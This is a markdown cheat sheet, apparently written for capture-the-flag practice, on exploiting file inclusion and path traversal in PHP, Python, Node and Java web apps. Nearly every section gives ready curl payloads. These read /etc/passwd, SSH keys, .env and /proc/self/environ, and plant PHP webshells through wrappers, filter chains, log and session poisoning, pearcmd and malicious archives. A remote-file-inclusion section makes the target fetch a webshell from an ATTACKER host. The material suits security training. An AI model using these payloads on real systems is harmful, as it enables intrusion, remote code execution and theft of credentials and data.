---
title: LFI, path traversal, PHP wrappers, log poisoning and RFI
category: web
tags: [lfi, local file inclusion, rfi, path traversal, directory traversal, php://filter, data://, php://input, expect://, zip://, phar://, filter chain, log poisoning, /proc/self/environ, session file, pearcmd, send_file, os.path.join, zip slip, nginx alias, werkzeug pin]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion, https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal, https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html, https://github.com/synacktiv/php_filter_chain_generator, https://github.com/synacktiv/php_filter_chains_oracle_exploit, https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it]
---
# LFI, path traversal, PHP wrappers, log poisoning and RFI

## Basic traversal and LFI detection
**When you see:** `?page=home`, `?file=report.pdf`, `?lang=en`, `?template=`, `/download?name=`, `/static/<path>`, `/image?img=`. Errors like `failed to open stream: No such file or directory`, `include(): Failed opening`, `FileNotFoundError`, `ENOENT`.
**Try:**
```bash
curl "http://target/?page=../../../../../../etc/passwd"
curl "http://target/?page=/etc/passwd"                             # absolute path (Python os.path.join drops prefix!)
curl "http://target/?page=....//....//....//etc/passwd"            # non-recursive ../ stripping
curl "http://target/?page=..%2f..%2f..%2fetc%2fpasswd"              # encoded
curl "http://target/?page=%252e%252e%252f%252e%252e%252fetc%252fpasswd"  # double-encoded
curl "http://target/?page=..%c0%af..%c0%afetc/passwd"               # overlong UTF-8 (old servers)
curl "http://target/?page=../../../etc/passwd%00"                   # null byte, PHP < 5.3.4
curl "http://target/?lang=../../../../etc/passwd%00.php"
curl --path-as-is "http://target/static/../../../../etc/passwd"     # stop curl from normalizing ../
```
**Pitfalls:** Use `--path-as-is` in curl and Burp Repeater (browsers normalize `../`). If the app appends `.php`, target PHP files or use wrappers. If it requires a prefix (`if startswith('/var/www/files')`), keep the prefix: `/var/www/files/../../../etc/passwd`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal

## Where the flag and secrets live (target file list)
**When you see:** Working file read; need to find the flag or escalate.
**Try:**
```text
/flag /flag.txt /app/flag.txt /home/<user>/flag.txt /root/flag.txt /var/www/html/flag.php /tmp/flag
/proc/self/environ          (env vars: FLAG=, SECRET_KEY=)     /proc/self/cmdline  (how app was started -> source path)
/proc/self/cwd/app.py       (source via cwd symlink)            /proc/self/cwd/.env
/proc/self/fd/0..20         (open files, logs, sqlite DBs)      /proc/self/maps /proc/self/status
/etc/passwd /etc/hosts /etc/hostname                            /proc/net/tcp /proc/net/arp (internal services)
/var/www/html/index.php config.php .env wp-config.php           /app/app.py /app/main.py /app/server.js /app/package.json
/etc/nginx/nginx.conf /etc/nginx/sites-enabled/default /etc/apache2/sites-enabled/000-default.conf
/var/log/apache2/access.log /var/log/nginx/access.log /var/log/auth.log
/root/.bash_history /home/*/.ssh/id_rsa /root/.ssh/id_rsa
Windows: C:\Windows\win.ini C:\inetpub\wwwroot\web.config C:\xampp\apache\conf\httpd.conf
```
**Pitfalls:** `/proc/self/environ` may be unreadable (permissions) but `/proc/1/environ` or `/proc/<pid>/environ` sometimes works. Flags in Docker often in `/` with a random name - you then need RCE or `/proc/self/fd` brute force.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html

## php://filter to read PHP source (base64, rot13, iconv)
**When you see:** PHP `include($_GET['page'] . '.php')` - including a PHP file executes it so you see nothing useful.
**Try:** Wrap the target in a filter so it is returned encoded instead of executed.
```bash
curl "http://target/?page=php://filter/convert.base64-encode/resource=index" | base64 -d
curl "http://target/?page=php://filter/convert.base64-encode/resource=config.php"
curl "http://target/?page=php://filter/read=string.rot13/resource=index.php"
curl "http://target/?page=php://filter/convert.iconv.utf-8.utf-16/resource=index.php"
curl "http://target/?page=pHp://FilTer/convert.base64-encode/resource=flag"          # case bypass for 'php://' filter
curl "http://target/?page=php://filter/zlib.deflate/convert.base64-encode/resource=index.php"
```
**Pitfalls:** If `.php` is appended, drop the extension in `resource=`. When a filter checks that the parameter contains a string like `index`, add it as a fake filter: `php://filter/convert.base64-encode/index/resource=flag` (unknown filters are ignored with a warning).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion

## PHP filter chain: LFI to RCE without any file write
**When you see:** You control the full path passed to `include`/`require` (even with `.php` appended, as long as you can use `php://filter`). No upload, no logs.
**Try:** Generate an iconv filter chain that synthesizes PHP code from nothing (`php://temp`).
```bash
git clone https://github.com/synacktiv/php_filter_chain_generator && cd php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>'
# use output as ?page=<chain> and add &0=id
curl "http://target/?page=$(python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>' | tail -1)&0=cat+/flag*"
```
**Pitfalls:** Chains are long (several KB) - may exceed URL limits; use POST if the parameter accepts it, or keep the PHP payload very short. Pad payload with spaces if it gets corrupted.
**Sources:** https://github.com/synacktiv/php_filter_chain_generator, https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it

## PHP filter chain oracle: blind file read (file_get_contents, md5_file, file_exists)
**When you see:** User path reaches a PHP file function whose output you do not see (e.g. `file_get_contents($x)` only used for a hash or size check, `getimagesize`, `md5_file`), but errors/time differ.
**Try:** Error-based oracle using memory exhaustion from iconv chains to leak the file byte by byte.
```bash
git clone https://github.com/synacktiv/php_filter_chains_oracle_exploit
python3 filters_chain_oracle_exploit.py --target http://target/index.php --file '/flag.txt' --parameter page --verb POST
```
**Pitfalls:** Slow; tune `--time_based_attack` / `--delay`. Requires PHP with iconv.
**Sources:** https://github.com/synacktiv/php_filter_chains_oracle_exploit

## data://, php://input, expect://, zip://, phar:// wrappers
**When you see:** PHP LFI and `allow_url_include=On` (data/input), `expect` extension, or an upload that accepts zip/images.
**Try:**
```bash
curl "http://target/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id"    # <?php system($_GET['c']);?>
curl "http://target/?page=data:text/plain,<?php system('id');?>"
curl -X POST "http://target/?page=php://input" --data '<?php system("cat /flag*"); ?>'
curl "http://target/?page=expect://id"
# zip: upload shell.zip containing shell.php (renamed to .jpg if needed)
zip shell.zip shell.php; mv shell.zip shell.jpg
curl "http://target/?page=zip://uploads/shell.jpg%23shell"          # %23 = '#', .php auto-appended
curl "http://target/?page=phar://uploads/shell.jpg/shell"
```
**Pitfalls:** `allow_url_include` is Off by default since PHP 5.2 so data:// and php://input usually fail; filter chains are the modern fallback. phar:// also triggers deserialization (see deserialization.md).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion

## Log poisoning (Apache/Nginx access log, SSH auth log, mail)
**When you see:** LFI with `include` (executes PHP) and the access log path is readable.
**Try:** Put PHP in the User-Agent, then include the log.
```bash
curl -s http://target/ -A '<?php system($_GET["c"]); ?>'
curl "http://target/?page=/var/log/apache2/access.log&c=id"
curl "http://target/?page=/var/log/nginx/access.log&c=cat+/flag*"
# other logs: /var/log/apache2/error.log (request path), /var/log/auth.log (ssh username), /var/mail/www-data, /proc/self/fd/N
```
**Pitfalls:** One broken PHP payload in the log (syntax error) kills every later include - get it right first time; use single quotes inside the UA carefully. Docker images often symlink logs to `/dev/stdout`, making them unusable.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html

## PHP session file and PHP_SESSION_UPLOAD_PROGRESS
**When you see:** LFI plus a value you control stored in `$_SESSION` (username, language), PHPSESSID cookie.
**Try:**
```bash
# 1) set a session var to PHP code (e.g. register username "<?php system($_GET['c']);?>")
# 2) include the session file
curl "http://target/?page=/var/lib/php/sessions/sess_<PHPSESSID>&c=id"      # also /tmp/sess_<id>, /var/lib/php5/sess_<id>
# No session_start? PHP_SESSION_UPLOAD_PROGRESS creates one (race against cleanup)
curl http://target/ -b 'PHPSESSID=pwn' -F 'PHP_SESSION_UPLOAD_PROGRESS=<?php system("id");?>' -F 'file=@big.bin'
curl "http://target/?page=/tmp/sess_pwn"
```
**Pitfalls:** Upload-progress method needs a race (session.upload_progress.cleanup=On default) - loop both requests in parallel.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/via-php_session_upload_progress.html

## pearcmd.php LFI to RCE (Docker php images)
**When you see:** LFI in an official `php:*-apache` Docker image (pear installed), `register_argc_argv=On` (default in Docker PHP images).
**Try:** Use pearcmd's `config-create` to write a file with PHP content.
```bash
curl --path-as-is "http://target/index.php?+config-create+/&page=/usr/local/lib/php/pearcmd.php&/<?=system(\$_GET[0])?>+/tmp/shell.php"
curl "http://target/index.php?page=/tmp/shell.php&0=id"
```
**Pitfalls:** Must send raw `<?` etc. without URL-encoding by the client (use `--path-as-is`, Burp). If `.php` is appended, include `/usr/local/lib/php/pearcmd` without extension.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html

## Python / Node / Java traversal sinks
**When you see:** Flask `send_file(os.path.join(BASE, name))`, `open(f"uploads/{name}")`, Express `res.sendFile(path.join(__dirname, req.query.f))`, `fs.readFile`, Java `new File(base, name)`.
**Try:**
```text
Python os.path.join("static", "/etc/passwd") -> "/etc/passwd"   (absolute path wins)
Python: ?f=..%2f..%2fapp.py   ?f=/proc/self/cwd/app.py
Node path.join collapses ../ but still escapes: ?f=../../../etc/passwd
Flask static with send_from_directory is safe; custom routes are not
Nginx alias misconfig: location /static { alias /app/static/; }  ->  /static../app.py
Spring/Tomcat: /..;/  ;  IIS: ..\  and  ..%5c
```
**Pitfalls:** `werkzeug.utils.secure_filename` strips traversal but `os.path.join` with absolute path still bites if not used. Node `path.normalize` + `startsWith` checks can be bypassed with symlinks or URL-encoded `%2e%2e`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal

## Werkzeug debug console PIN from file read
**When you see:** Flask `debug=True` (`/console` exists, tracebacks with console icon) plus an LFI.
**Try:** Read the values needed to compute the PIN, then compute it with the standard script.
```text
username: from /etc/passwd or /proc/self/environ (USER) ; modname: flask.app ; appname: Flask
path to flask/app.py: from a traceback (e.g. /usr/local/lib/python3.11/site-packages/flask/app.py)
MAC: /sys/class/net/eth0/address  -> int(mac.replace(':',''),16)
machine-id: /etc/machine-id (or /proc/sys/kernel/random/boot_id) + first line of /proc/self/cgroup after last '/'
```
**Pitfalls:** Newer Werkzeug uses SHA1 (older MD5); use the matching generation script from HackTricks "Werkzeug / Flask Debug". The console may also be locked to localhost (`trusted_hosts`) in Werkzeug >= 3.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/werkzeug.html

## Remote File Inclusion (RFI)
**When you see:** PHP include with `allow_url_include=On` (rare, but CTFs enable it), or Windows SMB includes.
**Try:**
```bash
echo '<?php system($_GET["c"]); ?>' > s.txt; python3 -m http.server 8000
curl "http://target/?page=http://ATTACKER:8000/s.txt&c=id"
curl "http://target/?page=http://ATTACKER:8000/s.txt%00"     # neutralize appended .php (old PHP) or use ?x= : s.txt?
curl "http://target/?page=\\\\ATTACKER\\share\\s.php"          # Windows UNC bypasses allow_url_include
```
**Pitfalls:** Serve the file as text (`.txt`) so your own server does not execute it. Requires the challenge server to reach you.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion

## Zip Slip / archive extraction traversal
**When you see:** Upload a .zip/.tar that the server extracts (theme upload, backup restore).
**Try:** Craft an archive with `../` entries or symlinks.
```bash
python3 -c "import zipfile;z=zipfile.ZipFile('evil.zip','w');z.writestr('../../../../var/www/html/s.php','<?php system(\$_GET[0]);?>');z.close()"
ln -s /flag.txt link.txt && zip --symlinks evil2.zip link.txt     # server extracts symlink; download it to read /flag
tar cvf evil.tar --absolute-names ../../app/templates/index.html
```
**Pitfalls:** Python `zipfile.extractall` sanitizes `..` since long ago but `tarfile.extractall` (pre-3.12 default filter) does not; symlink trick often works when traversal does not.
**Sources:** https://security.snyk.io/research/zip-slip-vulnerability
